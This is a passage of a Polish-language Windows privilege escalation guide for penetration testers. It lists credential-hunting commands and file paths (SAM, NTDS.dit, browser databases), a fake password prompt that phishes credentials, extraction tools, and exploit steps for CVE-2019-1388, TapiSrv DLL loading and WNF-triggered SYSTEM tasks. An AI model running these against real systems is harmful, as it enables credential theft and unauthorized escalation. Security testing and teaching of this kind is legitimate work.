Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>Poproś o dane logowania

Zawsze możesz **poprosić użytkownika o podanie jego danych logowania, a nawet danych innego użytkownika** , jeśli sądzisz, że może je znać (pamiętaj, że **bezpośrednie proszenie** klienta o **dane logowania** jest naprawdę **ryzykowne**):

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**Możliwe nazwy plików zawierających dane logowania**

Znane pliki, które jakiś czas temu zawierały **hasła** w **postaci jawnego tekstu** lub **Base64**

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Wariant listy nazw plików bez rozszerzenia Password Safe

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Bazy Password Safe v3 zazwyczaj używają rozszerzenia `.psafe3`. Pasującą nazwę pliku traktuj jako potencjalny zaszyfrowany sejf; sama jego obecność nie oznacza, że można go odczytać, odblokować ani użyć zapisanych w nim danych logowania. Sprawdzając, gdzie przechowywane są takie pliki, przejrzyj dostępne profile użytkowników i skonfigurowane katalogi główne udostępnianych plików.

Czytelny plik KeePass `.kdbx` jest podobnie jedynie wskazówką prowadzącą do zaszyfrowanego sejfu. Do jego odblokowania potrzebne jest prawidłowe hasło główne oraz każdy skonfigurowany plik klucza lub czynnik powiązany z kontem. Jeśli autoryzowany przegląd wykryje w rekordzie parę skrótów LM:NT, zweryfikuj wskazane konto oraz to, czy skrót NT jest aktualny i akceptowany przez usługę NTLM celu, zanim rozważysz [pass-the-hash](../ntlm/README.md#pass-the-hash). Wpis w sejfie sam w sobie nie nadaje uprawnień Administratora ani SYSTEM; dostęp do zdalnej usługi, uprawnienia konta i ewentualny odrębny krok uruchomienia usługi również muszą być zapewnione. Inwentaryzacja powinna podawać ścieżkę do sejfu i informację o możliwości jego odczytu, a nie wyświetlać bazy danych ani zapisanych danych logowania.

Przeszukaj wszystkie proponowane pliki:

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Wariant polecenia wyszukiwania bez rozszerzenia Password Safe

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>Dane logowania w Koszu

Sprawdź również Kosz w poszukiwaniu zapisanych w nim danych logowania

Sprawdź dostępne wpisy Kosza pod kątem usuniętych kopii zapasowych i archiwów konfiguracji, a także plików, których nazwy wyraźnie nawiązują do danych logowania. Przydatna kopia zapasowa `.7z`, `.zip` lub `.rar` może mieć kilka miesięcy i zwyczajną nazwę pliku. System Windows przechowuje pierwotną ścieżkę i czas usunięcia w rekordzie `$I`, a usunięty plik jako powiązany wpis `$R`; przed otwarciem archiwum sprawdź metadane oraz uprawnienia bieżącej tożsamości do odczytu. Widoczność zależy od woluminu, identyfikatora SID użytkownika i uprawnień do pliku, dlatego pusta lista nie dowodzi, że nie istnieje żadna kopia zapasowa możliwa do odzyskania. Traktuj nazwę archiwum jako obiekt do sprawdzenia, a nie dowód, że zawiera ono prawidłowy sekret.

Dostępny usunięty plik `.pfx` może również wskazywać na możliwość **podpisywania kodu** . Jeśli zawiera dostępny klucz prywatny, można nim podpisać zmieniony skrypt PowerShell; [PowerShell wymaga certyfikatu do podpisywania kodu z kluczem prywatnym](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), a [reguły wydawcy AppLocker oceniają tożsamość podpisującego i zakres reguły](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker). Wykonanie między kontami wymaga, aby bieżąca tożsamość mogła modyfikować konkretny skrypt, obowiązująca reguła akceptowała wynikowy podpis dla skryptu i konta docelowego, a zaplanowane zadanie lub inny proces działający z wyższymi uprawnieniami faktycznie go uruchamiał. Sama nazwa pliku `.pfx`, podmiot certyfikatu ani skrypt z prawami zapisu nie potwierdzają istnienia całego łańcucha. Przed otwarciem materiału z kluczem prywatnym lub uruchomieniem zadania sprawdź metadane, listy ACL, zasady i zaplanowane polecenie.

Sprawdź też dostępne bazy danych profili klientów komunikacyjnych, notatki i odebrane pliki w poszukiwaniu wskazówek dotyczących poświadczeń. Eksport klucza odzyskiwania BitLocker może być zapisany w formacie HTML lub TXT, czasem w nazwanym archiwum kopii zapasowej. Takie materiały mogą zapewnić dostęp do osobnego zaszyfrowanego woluminu danych zawierającego starsze kopie zapasowe; wolumin i archiwum sprawdzaj tylko wtedy, gdy masz na to upoważnienie. Jeśli kopia zapasowa zawiera `NTDS.dit`, odzyskanie poświadczeń domenowych w trybie offline wymaga również pasującego ula rejestru `SYSTEM`, zgodnie z opisem w [procedurze dotyczącej kopii zapasowych i grup uprzywilejowanych](../active-directory-methodology/privileged-groups-and-token-privileges.md). Same nazwy plików i zablokowany wolumin nie potwierdzają istnienia użytecznego klucza odzyskiwania ani kopii zapasowej domeny.

Aby **odzyskać hasła** zapisane przez różne programy, możesz użyć: [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>W rejestrze

**Inne możliwe klucze rejestru zawierające poświadczenia**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**Wyodrębnianie kluczy OpenSSH z rejestru.**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>Historia przeglądania

Sprawdź, czy istnieją bazy danych, w których przechowywane są hasła z przeglądarek **Chrome lub Firefox** .\
Sprawdź, czy istnieją bazy danych, w których przechowywane są hasła z przeglądarek **Chrome, Edge lub Firefox** .\
Sprawdź też historię, zakładki i ulubione przeglądarek — być może są tam zapisane **hasła** .

W typowym profilu Edge **Default** bieżącego użytkownika plik `Login Data` znajduje się w katalogu `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default`, natomiast plik `Local State` znajduje się w jego katalogu nadrzędnym, `User Data`. [Firma Microsoft opisuje domyślną lokalizację profilu](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars); inny profil lub zasada `UserDataDir` mogą zmienić tę lokalizację. Obecność plików to jedynie wskazówka dotycząca magazynu poświadczeń: potwierdź, że pliki można odczytać, że masz dostęp do kontekstu DPAPI danego użytkownika lub innych uprawnionych materiałów kluczowych oraz że zapisane logowanie należy do konta o wyższych uprawnieniach. Samo wyliczenie ścieżek nie wymaga otwierania bazy danych ani wyświetlania odszyfrowanych haseł.

W przypadku Firefoksa [Mozilla informuje](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile), że pliki `key4.db` i `logins.json` w profilu stanowią parę: plik klucza i plik zaszyfrowanych danych logowania. Ich obecność to jedynie wskazówka: sprawdź, czy oba pliki można odczytać, czy istnieją zapisane wpisy oraz czy hasło główne chroni klucz, zanim uznasz, że poświadczenia są dostępne do użycia. Jeśli odzyskane poświadczenie należy do konta domenowego, osobno sprawdź efektywne uprawnienia tego konta do zarządzania grupami oraz [uprawnienia grupy do odczytu lub odszyfrowania hasła LAPS](../active-directory-methodology/laps.md); same artefakty przeglądarki nie potwierdzają ścieżki do uprawnień administratora.

Narzędzia do wyodrębniania haseł z przeglądarek:

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**Nadpisywanie bibliotek DLL COM**

**Component Object Model (COM)** to technologia wbudowana w system operacyjny Windows, która umożliwia **komunikację** między składnikami oprogramowania napisanymi w różnych językach. Każda klasa COM jest **identyfikowana za pomocą identyfikatora klasy (CLSID)** , a każdy składnik udostępnia funkcje za pośrednictwem co najmniej jednego interfejsu, identyfikowanego za pomocą identyfikatora interfejsu (IID).

Klasy i interfejsy COM są definiowane w rejestrze odpowiednio pod kluczami **HKEY\CLASSES\ROOT\CLSID** i **HKEY\CLASSES\ROOT\Interface** . Ten rejestr powstaje przez połączenie **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.**

W kluczach CLSID tego rejestru można znaleźć podrzędny klucz **InProcServer32** , który zawiera **wartość domyślną** wskazującą na **plik DLL** oraz wartość o nazwie **ThreadingModel** , która może mieć wartość **Apartment** (jednowątkowy), **Free** (wielowątkowy), **Both** (jedno- lub wielowątkowy) albo **Neutral** (niezależny od wątku).

![Historia przeglądarki — nadpisywanie bibliotek DLL COM: W kluczach CLSID tego rejestru można znaleźć podrzędny klucz InProcServer32, który zawiera wartość domyślną wskazującą na plik DLL oraz wartość...](<../../images/image (729).png>)

Zasadniczo, jeśli możesz **nadpisać dowolny plik DLL** , który ma zostać uruchomiony, możesz **eskalować uprawnienia** , jeśli plik DLL zostanie uruchomiony przez innego użytkownika.

Aby dowiedzieć się, jak atakujący wykorzystują przejmowanie COM jako mechanizm utrwalania dostępu, sprawdź:


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**Wyszukiwanie ogólnych haseł w plikach i rejestrze**

**Wyszukiwanie zawartości plików**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**Wyszukiwanie pliku o określonej nazwie**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**Wyszukiwanie nazw kluczy i haseł w rejestrze**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>Narzędzia do wyszukiwania haseł

[**MSF-Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials) **to wtyczka msf** , którą stworzyłem, aby **automatycznie uruchamiać każdy moduł POST Metasploit wyszukujący dane uwierzytelniające** na zaatakowanym komputerze.\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) automatycznie wyszukuje wszystkie pliki zawierające hasła wymienione na tej stronie.\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne) to kolejne świetne narzędzie do wyodrębniania haseł z systemu.

Narzędzie [**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) wyszukuje **sesje**, **nazwy użytkowników** i **hasła** zapisane przez różne narzędzia w postaci jawnego tekstu (PuTTY, WinSCP, FileZilla, SuperPuTTY i RDP)

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>Ujawnione uchwyty

Wyobraź sobie, że **proces działający jako SYSTEM otwiera nowy proces** (`OpenProcess()`) z **pełnym dostępem**. Ten sam proces **tworzy również nowy proces** (`CreateProcess()`) **z niskimi uprawnieniami, ale dziedziczący wszystkie otwarte uchwyty procesu nadrzędnego**.\
Następnie, jeśli masz **pełny dostęp do procesu o niskich uprawnieniach**, możesz przejąć **otwarty uchwyt do utworzonego procesu uprzywilejowanego** za pomocą `OpenProcess()` i **wstrzyknąć kod powłoki**.\
[Przeczytaj ten przykład, aby dowiedzieć się więcej o tym, **jak wykryć i wykorzystać tę lukę**.](leaked-handle-exploitation.md)\
[Przeczytaj **ten inny wpis, aby uzyskać pełniejsze wyjaśnienie, jak testować i nadużywać innych otwartych uchwytów procesów i wątków dziedziczonych z różnymi poziomami uprawnień (nie tylko pełnym dostępem)**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/).

## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Podszywanie się pod klienta potoku nazwanego

Segmenty pamięci współdzielonej, określane jako **potoki**, umożliwiają komunikację między procesami i przesyłanie danych.

System Windows udostępnia funkcję o nazwie **potoki nazwane**, która umożliwia niepowiązanym procesom współdzielenie danych, nawet za pośrednictwem różnych sieci. Przypomina to architekturę klient/serwer, w której role określa się jako **serwer potoku nazwanego** i **klient potoku nazwanego**.

Gdy **klient** wysyła dane przez potok, **serwer** , który go skonfigurował, może **przyjąć tożsamość** **klienta**, jeśli ma wymagane uprawnienia **SeImpersonate** . Zidentyfikowanie **uprzywilejowanego procesu** , który komunikuje się za pośrednictwem potoku, pod który możesz się podszyć, daje możliwość **uzyskania wyższych uprawnień** przez przyjęcie tożsamości tego procesu, gdy wejdzie w interakcję z utworzonym przez ciebie potokiem. Instrukcje dotyczące przeprowadzenia takiego ataku znajdziesz w przydatnych poradnikach [**tutaj**](named-pipe-client-impersonation.md) i [**tutaj**](#from-high-integrity-to-system).

Ponadto poniższe narzędzie umożliwia **przechwytywanie komunikacji potoku nazwanego za pomocą narzędzia takiego jak Burp:** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **oraz to narzędzie umożliwia wyświetlenie listy wszystkich potoków i ich podgląd w celu znalezienia sposobów na eskalację uprawnień** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Zdalny zapis DWORD do tapsrv w usłudze telefonicznej prowadzący do zdalnego wykonania kodu

Usługa telefoniczna (TapiSrv) w trybie serwera udostępnia `\\pipe\\tapsrv` (MS-TRP). Zdalny, uwierzytelniony klient może wykorzystać asynchroniczną ścieżkę zdarzeń opartą na mailslotach, aby zmienić `ClientAttach` w dowolny **zapis 4 bajtów** do dowolnego istniejącego pliku, do którego może zapisywać `NETWORK SERVICE`, a następnie uzyskać uprawnienia administratora usługi telefonicznej i załadować dowolną bibliotekę DLL jako ta usługa. Pełny przebieg:

- `ClientAttach` z ustawionym `pszDomainUser` na istniejącą ścieżkę, do której można zapisywać → usługa otwiera ten plik za pomocą `CreateFileW(..., OPEN_EXISTING)` i używa go do asynchronicznego zapisu zdarzeń.
- Każde zdarzenie zapisuje kontrolowaną przez atakującego wartość `InitContext` z `Initialize` do tego uchwytu. Zarejestruj aplikację linii za pomocą `LRegisterRequestRecipient` (`Req_Func 61`), wywołaj `TRequestMakeCall` (`Req_Func 121`), pobierz dane przez `GetAsyncEvents` (`Req_Func 0`), a następnie wyrejestruj ją lub zamknij, aby powtarzać deterministyczne zapisy.
- Dodaj siebie do `[TapiAdministrators]` w pliku `C:\Windows\TAPI\tsec.ini`, połącz się ponownie, a następnie wywołaj `GetUIDllName` z dowolną ścieżką do biblioteki DLL, aby uruchomić `TSPI_providerUIIdentify` jako `NETWORK SERVICE`.

Więcej szczegółów:

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>Różne

### <span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Rozszerzenia plików, które mogą uruchamiać kod w systemie Windows

Zajrzyj na stronę **[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Nadużycia obsługi protokołów / ShellExecute za pośrednictwem rendererów Markdown

Klikalne linki Markdown przekazane do `ShellExecuteExW` mogą uruchamiać niebezpieczne procedury obsługi URI (`file:`, `ms-appinstaller:` lub dowolny zarejestrowany schemat) i wykonywać pliki kontrolowane przez atakującego z uprawnieniami bieżącego użytkownika. Zobacz:

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**Monitorowanie wierszy poleceń w poszukiwaniu haseł**

Po uzyskaniu powłoki użytkownika mogą być wykonywane zaplanowane zadania lub inne procesy, które **przekazują dane uwierzytelniające w wierszu poleceń**. Poniższy skrypt co dwie sekundy przechwytuje wiersze poleceń procesów i porównuje bieżący stan z poprzednim, wyświetlając wszelkie różnice.

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>Kradzież haseł z procesów

## <span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>Od użytkownika o niskich uprawnieniach do NT\AUTHORITY SYSTEM (CVE-2019-1388) / obejście UAC

Jeśli masz dostęp do interfejsu graficznego (przez konsolę lub RDP), a funkcja UAC jest włączona, w niektórych wersjach systemu Microsoft Windows można uruchomić terminal lub dowolny inny proces, na przykład „NT\AUTHORITY SYSTEM”, z poziomu użytkownika bez podwyższonych uprawnień.

Pozwala to jednocześnie eskalować uprawnienia i obejść UAC, wykorzystując tę samą lukę. Ponadto nie trzeba niczego instalować, a plik binarny używany w tym procesie jest podpisany i wydany przez firmę Microsoft.

Do systemów, których dotyczy problem, należą:

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

Aby wykorzystać tę lukę, należy wykonać następujące kroki:

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

Wszystkie niezbędne pliki i informacje znajdziesz w następującym repozytorium GitHub:

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>Od administratora o średnim poziomie integralności do wysokiego poziomu integralności / obejście UAC

Przeczytaj to, aby **dowiedzieć się więcej o poziomach integralności**:


{{#ref}}
integrity-levels.md
{{#endref}}

Następnie **przeczytaj to, aby dowiedzieć się więcej o UAC i sposobach jego obejścia:**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>Przesyłanie dowiązań Junction do katalogu udostępnianego przez serwer

Aplikacja może utworzyć przewidywalny podkatalog do przesyłania plików, zapisać w nim plik o nazwie podanej przez wywołującego, a następnie go przetworzyć. Jeśli użytkownik o niskich uprawnieniach może usunąć ten podkatalog i zastąpić go dowiązaniem Junction NTFS przed zapisem po stronie serwera, zapis może trafić przez to dowiązanie do katalogu udostępnianego przez serwer WWW. Umieszczony tam skrypt może zostać uruchomiony z tożsamością usługi WWW, jeśli serwer wykonuje pliki tego typu. Jest to zależna od aplikacji granica dowolnego zapisu; sam katalog do przesyłania plików z prawem zapisu ani istniejące dowiązanie Junction nie stanowią dowodu.

Sprawdź dokładny sposób konstruowania ścieżki i moment działania procedury obsługi przesyłania, efektywne uprawnienia użytkownika do usuwania i tworzenia podkatalogu, efektywne listy ACL miejsca docelowego, to, czy mechanizm zapisu podąża za punktami ponownej analizy, oraz czy serwer WWW wykonuje pliki w tym miejscu. Osobno potwierdź tożsamości procesów mechanizmu zapisu i serwera WWW. Pasywna inwentaryzacja może ujawnić listy ACL katalogów i metadane punktów ponownej analizy, ale nie pozwala ustalić zachowania procedury obsługi ani przewidzieć przyszłej zamiany na dowiązanie Junction. Jeśli wykonanie następuje na koncie usługi, przed rozważeniem jakiejkolwiek odrębnej ścieżki wykorzystującej uprawnienia tokenu sprawdź **rzeczywisty token procesu** .

## <span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>Czyszczenie uprzywilejowanego zaplanowanego zadania wyzwalane przez WNF

Zaplanowane zadanie, które blokuje ręczne uruchomienie, może nadal udostępniać wyzwalacz dostępny dla użytkownika bez podwyższonych uprawnień. Podczas audytu zadania z podwyższonymi uprawnieniami wyeksportuj jego plik XML i sprawdź **wszystkie** wyzwalacze, a także listę DACL zadania, podmiot zabezpieczeń i akcję. W szczególności `WnfStateChangeTrigger` wskazuje stan Windows Notification Facility (WNF); jeśli zabezpieczenia tego stanu zezwalają bieżącemu użytkownikowi na opublikowanie aktualizacji, użytkownik może pośrednio uruchomić zadanie z skonfigurowaną dla niego tożsamością, mimo `<AllowStartOnDemand>false</AllowStartOnDemand>`.<sup>[[43]](#references)</sup>

Na przykład zadanie Recall `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` działało jako SYSTEM, akceptowało aktualizacje stanu WNF `7508BCA32C079E41` od zwykłego użytkownika, a następnie sprawdzało `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}`, nawet gdy funkcja Recall była wyłączona.<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

Aby sprawdzić możliwość wywołania, rozwiąż adres `ZwUpdateWnfStateData` z `ntdll.dll`, prześlij pustą aktualizację dla ośmiobajtowej nazwy stanu i skoreluj status zwrócony przez funkcję z danymi o ostatnim uruchomieniu zadania lub aktywnością w Procmon. Poniższa uproszczona sonda używa sekwencji bajtów z przykładu zadania Recall; podstaw bajty wyeksportowane dla testowanego zadania.<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>Zmiana rekurencyjnego czyszczenia w uprzywilejowane usuwanie

Przydatnym prymitywem nie jest sam wyzwalacz, lecz uprzywilejowana procedura czyszczenia, która przyjmuje katalog kontrolowany przez atakującego. Prześledź operację od wyliczania po końcową modyfikację: wykrywanie profilu/sesji, elementy potomne wybierane za pomocą symboli wieloznacznych, `SHCreateItemFromParsingName` i `IFileOperation::DeleteItem` to mocne oznaki, że wcześniej sprawdzona ścieżka zostanie później przejrzana rekurencyjnie. Jeśli obiekty potomne nie są otwierane względem uchwytów zaufanych katalogów i weryfikowane przed usunięciem, atakujący może zmienić sposób rozwiązywania ścieżki między wyliczeniem a użyciem.<sup>[[43]](#references)</sup>

